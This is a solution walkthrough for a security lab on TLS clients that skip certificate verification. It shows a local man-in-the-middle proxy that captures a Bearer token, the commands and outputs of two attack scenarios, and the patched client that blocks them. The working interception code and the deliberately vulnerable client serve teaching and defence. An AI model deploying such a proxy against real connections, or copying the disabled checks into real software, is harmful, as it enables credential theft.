# Solution — Lab 02.3 TLS without verification is a MITM waiting to happen

> **Spoiler warning.** Try the [LAB.md](LAB.md) steps first, especially inspecting the certificates with `openssl` before you run the attack.
>
> **Time to follow along:** 25–40 minutes.
> **Where to run it:** everything runs from `modules/02-networking/labs/tls-mitm/`. Python 3 stdlib `ssl` + the `openssl` CLI. The lab PKI is written to `/tmp/labpki`.

---

## 1. The bug in one paragraph

`vulnerable/client.py` uses TLS but turns off the two checks that make TLS *mean* anything:

```python
ctx.check_hostname = False      # BUG 1: don't compare the cert's name with bank.test
ctx.verify_mode = ssl.CERT_NONE # BUG 2: don't check the cert chains to a trusted CA
```

This is the code you get when someone hits `CERTIFICATE_VERIFY_FAILED` in dev and pastes the first answer from the internet (`verify=False`, `curl -k`, `InsecureSkipVerify: true`, `rejectUnauthorized: false`). The connection is still *encrypted* — but encryption without authentication only stops passive sniffing. An active man-in-the-middle terminates the victim's TLS with **any** certificate it likes, reads the `Authorization: Bearer` token in plaintext, and forwards the request upstream so the victim sees a normal `200 OK` and notices nothing.

---

## 2. Background you need

Read the **Module 02 README** on TLS. A TLS server proves its identity with three things, and the client must check all of them:

1. **Chain of trust** — the server's certificate is signed, up through intermediates, to a **trust anchor (root CA)** the client already holds (`--cafile`). A self-signed cert fails here.
2. **Name match** — the leaf certificate's `subjectAltName` contains the exact name the client intended to reach (`bank.test`). A valid cert for a *different* name fails here.
3. **Proof of possession** — in the `CertificateVerify` message the server signs the handshake transcript with the certificate's **private key**. Copying someone's public certificate is useless without their private key.

The attacker can satisfy (3) only for keys they own. So they're forced to present a cert that fails (1) *or* (2). The lab gives you one of each:

| Cert | Subject/SAN | Issued by | Fails which check |
|---|---|---|---|
| `evil-self.pem` | `bank.test` | **itself** | (1) chain — self-signed |
| `attacker-test.pem` | `attacker.test` | Lab Root CA | (2) name — wrong hostname |

---

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/02-networking/labs/tls-mitm
```

### Step 1 — Build the lab PKI and inspect the certificates

```bash
bash exploit/gen_certs.sh /tmp/labpki
openssl verify -CAfile /tmp/labpki/ca.pem /tmp/labpki/server.pem \
        /tmp/labpki/attacker-test.pem /tmp/labpki/evil-self.pem
```

Real output:

```
certs generated with OpenSSL 3.0.13 30 Jan 2024 (Library: OpenSSL 3.0.13 30 Jan 2024)
CN = bank.test
error 18 at 0 depth lookup: self-signed certificate
error /tmp/labpki/evil-self.pem: verification failed
/tmp/labpki/server.pem: OK
/tmp/labpki/attacker-test.pem: OK
```

**What it means.** `openssl verify` only checks the **chain** (check #1). `server.pem` and `attacker-test.pem` both say `OK` — both chain to the lab CA. `evil-self.pem` fails with `error 18 ... self-signed certificate`. Crucially, the chain check says **nothing about the name**: `attacker-test.pem` is `OK` here despite being for `attacker.test`. That gap is exactly check #2, which `openssl verify` doesn't do and the vulnerable client doesn't either.

Inspect the real server cert's fields:

```bash
openssl x509 -in /tmp/labpki/server.pem -noout -issuer -subject \
        -ext subjectAltName,extendedKeyUsage,basicConstraints
```

Real output:

```
issuer=CN = Lab Root CA
subject=CN = bank.test
X509v3 Subject Alternative Name:
    DNS:bank.test
X509v3 Extended Key Usage:
    TLS Web Server Authentication
X509v3 Basic Constraints:
    CA:FALSE
```

The public key is EC P-256 (`Public-Key: (256 bit)`, `id-ecPublicKey`). Note the SAN (`DNS:bank.test`) — that's the field check #2 compares against the hostname — and `CA:FALSE` (a leaf cert cannot itself sign others).

### Step 2 — Start the real server

```bash
python3 common/bank_server.py --port 18401 --cert /tmp/labpki/server.pem --key /tmp/labpki/server.key &
sleep 0.6
```

### Step 3 — Attack scenario A: self-signed cert vs the vulnerable client

```bash
python3 exploit/mitm.py --listen 18402 \
    --cert /tmp/labpki/evil-self.pem --key /tmp/labpki/evil-self.key \
    --upstream 127.0.0.1:18401 --cafile /tmp/labpki/ca.pem --client vulnerable/client.py
```

Real output:

```
[mitm] captured -> Bearer s3cr3t-session-token-4242
[victim] client got: HTTP/1.0 200 OK
EXPLOIT SUCCEEDED: credentials read in plaintext by the MITM
```

**Under the hood:**

```
 victim  ══TLS #1 (evil-self cert)══▶  MITM  ══TLS #2 (real, verified)══▶  bank.test
 thinks it's talking to bank.test       │                                   answers 200 OK
                                         └── plaintext here: logs the Bearer token
```

The victim does **two** TLS handshakes' worth of encryption — one with the attacker, one the attacker does with the real bank — but neither protects it, because the victim never checked *who* holds the other key. The attacker reads the token cleanly and relays the request, so the victim still gets `200 OK`.

### Step 4 — Attack scenario B: valid-chain, wrong-name cert vs the vulnerable client

```bash
python3 exploit/mitm.py --listen 18403 \
    --cert /tmp/labpki/attacker-test.pem --key /tmp/labpki/attacker-test.key \
    --upstream 127.0.0.1:18401 --cafile /tmp/labpki/ca.pem --client vulnerable/client.py
```

Real output:

```
[mitm] captured -> Bearer s3cr3t-session-token-4242
[victim] client got: HTTP/1.0 200 OK
EXPLOIT SUCCEEDED: credentials read in plaintext by the MITM
```

This models "anyone can get a real cert for a domain they own." It defeats the very common bug of checking the chain but **not** the hostname — a client that trusts any CA-issued cert would accept `attacker.test` for a connection to `bank.test`.

### Step 5 — Run both scenarios against the patched client

```bash
python3 exploit/mitm.py --listen 18404 --cert /tmp/labpki/evil-self.pem --key /tmp/labpki/evil-self.key \
    --upstream 127.0.0.1:18401 --cafile /tmp/labpki/ca.pem --client patched/client.py
python3 exploit/mitm.py --listen 18405 --cert /tmp/labpki/attacker-test.pem --key /tmp/labpki/attacker-test.key \
    --upstream 127.0.0.1:18401 --cafile /tmp/labpki/ca.pem --client patched/client.py
```

Real output — **two different rejection reasons**:

```
[mitm] victim aborted the handshake: TLSV1_ALERT_UNKNOWN_CA
[victim] client refused connection: [SSL: CERTIFICATE_VERIFY_FAILED] certificate verify failed: self-signed certificate (_ssl.c:1035)
EXPLOIT FAILED: client refused our certificate; nothing captured
```

```
[mitm] victim aborted the handshake: SSLV3_ALERT_BAD_CERTIFICATE
[victim] client refused connection: [SSL: CERTIFICATE_VERIFY_FAILED] certificate verify failed: Hostname mismatch, certificate is not valid for 'bank.test'. (_ssl.c:1035)
EXPLOIT FAILED: client refused our certificate; nothing captured
```

The self-signed cert fails check #1 (`self-signed certificate` / the client sends an `unknown CA` alert). The CA-issued `attacker.test` cert passes the chain but fails check #2 (`Hostname mismatch` / `bad certificate` alert). In both cases the client aborts the handshake **before** sending the token, so `[mitm] captured` never prints.

---

## 4. The exploit, explained line by line

`exploit/mitm.py` is a transparent TLS proxy. The attacker terminates the victim's TLS with whatever cert it was given:

```python
ctx_srv = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx_srv.load_cert_chain(a.cert, a.key)          # evil-self OR attacker-test
```

and — note the irony — connects *upstream* to the real bank with **proper verification**, because the attacker wants the real response to relay back:

```python
ctx_up = ssl.create_default_context(cafile=a.cafile)   # the attacker verifies properly!
```

The capture is the whole point — once TLS #1 is terminated, the request is plaintext in the attacker's memory:

```python
victim = ctx_srv.wrap_socket(raw, server_side=True)   # if this succeeds, we win
req = victim.recv(4096)
m = re.search(rb"Authorization: (.+?)\r\n", req)
if m:
    captured.append(m.group(1).decode())
    print(f"[mitm] captured -> {m.group(1).decode()}")
```

Then it forwards the request upstream and relays the answer, so the victim sees success:

```python
with ctx_up.wrap_socket(r, server_hostname="bank.test") as up:
    up.sendall(req)                 # forward
    victim.sendall(up.recv(4096))   # relay the real 200 OK back
```

The key line that decides win or lose is `victim = ctx_srv.wrap_socket(...)`. Against the vulnerable client it succeeds (the client checks nothing). Against the patched client it raises an `SSLError` — caught by the `except` that prints `victim aborted the handshake` — so `captured` stays empty and the script returns failure.

---

## 5. The fix, explained

Vulnerable vs patched, side by side:

```python
# vulnerable/client.py                         # patched/client.py
ctx = ssl.SSLContext(PROTOCOL_TLS_CLIENT)       ctx = ssl.create_default_context(cafile=a.cafile)
ctx.check_hostname = False                      # (default True)
ctx.verify_mode = ssl.CERT_NONE                 # (default CERT_REQUIRED)
                                                ctx.minimum_version = ssl.TLSVersion.TLSv1_2
                                                assert ctx.verify_mode == ssl.CERT_REQUIRED and ctx.check_hostname
with ctx.wrap_socket(raw, server_hostname=a.host) as s:   # same line in both
```

`ssl.create_default_context(cafile=...)` flips both checks back on in one call: `verify_mode = CERT_REQUIRED` (check the chain) and `check_hostname = True` (check the name). The `server_hostname="bank.test"` argument does double duty — it sends SNI *and*, with `check_hostname=True`, sets the name the SAN must match.

During the handshake the patched client now checks, in order:

1. the chain signs up to a trust anchor in `--cafile` → **self-signed attacker cert fails here**;
2. validity dates, key usage/EKU (`serverAuth`), CA basic constraints;
3. the leaf's SAN contains `bank.test` → **valid cert for `attacker.test` fails here**;
4. the server proves possession of the private key (CertificateVerify) → a copied public cert is useless.

Only after all four does it send the token. That's why the two attacker certs produce two *different* errors (`self-signed certificate` vs `Hostname mismatch`) — they fail at different steps.

**What the patch does NOT cover:**

- A **mis-issued** certificate for `bank.test` from *any* CA in the client's trust store — a CA compromise (DigiNotar, 2011) or a corporate TLS-inspection root installed on the machine. The patch trusts every CA in `--cafile` equally. Mitigations: Certificate Transparency monitoring, CAA DNS records, and public-key **pinning** for mobile/IoT (stretch goal 1) with a backup pin and rotation plan.
- A **compromised endpoint** (malware on client or server) — TLS can't help once a key is stolen.
- **Downgrade to plaintext before TLS** — an initial `http://` request with no HSTS, or SMTP STARTTLS stripping. Use HSTS preload and MTA-STS.

---

## 6. Verify

```bash
bash test.sh
```

Real output (trimmed with `...`):

```
== sanity: both clients work against the real server ==
  ok   vulnerable client -> real bank.test
  ok   patched client -> real bank.test
== vulnerable client vs MITM (evil-self) ==
[mitm] captured -> Bearer s3cr3t-session-token-4242
EXPLOIT SUCCEEDED: credentials read in plaintext by the MITM
  ok   exploit succeeded
== patched client vs MITM (evil-self) ==
...certificate verify failed: self-signed certificate...
  ok   exploit failed
== vulnerable client vs MITM (attacker-test) ==
EXPLOIT SUCCEEDED: credentials read in plaintext by the MITM
  ok   exploit succeeded
== patched client vs MITM (attacker-test) ==
...certificate verify failed: Hostname mismatch, certificate is not valid for 'bank.test'...
  ok   exploit failed
PASS
```

Exit code 0. The "sanity" block proves the patched client isn't just rejecting everything — it still talks to the *real* server fine.

---

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `cert generation failed` | No `openssl` CLI and the `cryptography` package missing for the fallback | Install OpenSSL, or `pip install cryptography` for `gen_certs.py` |
| Patched client fails even against the *real* server | Wrong `--cafile`, or `--host` doesn't match the server cert SAN | Use `/tmp/labpki/ca.pem` and `--host bank.test` |
| `openssl verify` says `attacker-test.pem: OK` — "isn't that a bug?" | `verify` only checks the chain, not the name | That's the lesson — hostname check is a *separate* step (check #2) |
| MITM shows `captured` against the patched client | You pointed it at `vulnerable/client.py` by mistake | Pass `--client patched/client.py` |
| `address already in use` | A previous `bank_server.py`/`mitm.py` is still bound | `kill` the leftover PIDs; each scenario above uses a distinct listen port |
| Both patched errors look the same | You're reading the generic `CERTIFICATE_VERIFY_FAILED` prefix | Read the suffix: `self-signed certificate` vs `Hostname mismatch` |

---

## 8. Check your understanding

<details><summary>1. The traffic is encrypted. Why doesn't that stop the MITM?</summary>

Encryption gives confidentiality *with whoever holds the other key*. Without authentication (certificate verification) you don't know who that is. The MITM simply becomes the "other key" for the victim — it terminates TLS with its own cert — and runs a second, properly verified TLS session to the real bank. Confidentiality is intact on each leg; the victim just has a secure channel to the *wrong party*.
</details>

<details><summary>2. `openssl verify` says `attacker-test.pem: OK`. Why does the patched client still reject it?</summary>

`openssl verify` only validates the certificate **chain** (does it sign up to a trusted CA?). It does not check the **hostname**. `attacker-test.pem` chains to the lab CA, so the chain is fine — but its SAN is `attacker.test`, not `bank.test`. The patched client does the extra hostname check (`check_hostname=True`) and rejects it with `Hostname mismatch`.
</details>

<details><summary>3. Why do the two attacker certs produce different error messages?</summary>

They fail different verification steps. `evil-self.pem` is self-signed, so it fails the **chain** check (step 1) → `self-signed certificate` / `unknown CA` alert. `attacker-test.pem` has a valid chain but the wrong name, so it passes step 1 and fails the **hostname** check (step 3) → `Hostname mismatch` / `bad certificate` alert.
</details>

<details><summary>4. The attacker's cert is valid for `attacker.test`. Why can't they just use the real `server.pem` they can download from the bank?</summary>

Because TLS requires **proof of possession of the private key** (the CertificateVerify signature over the handshake transcript). The public `server.pem` is downloadable, but without the matching private key the attacker can't produce that signature, so the handshake fails. Certificates authenticate by proving you hold a secret, not by showing a public document.
</details>

<details><summary>5. The patched client checks the chain and the hostname. Name an attack it still doesn't stop, and the defence.</summary>

A **mis-issued certificate for `bank.test`** from any CA the client trusts — e.g. a compromised CA, or a corporate TLS-inspection root added to the trust store. The patch trusts all CAs in `--cafile` equally. Defences: Certificate Transparency monitoring (watch the CT logs for unexpected certs for your domain), CAA records (restrict which CAs may issue), and public-key pinning for clients you control.
</details>
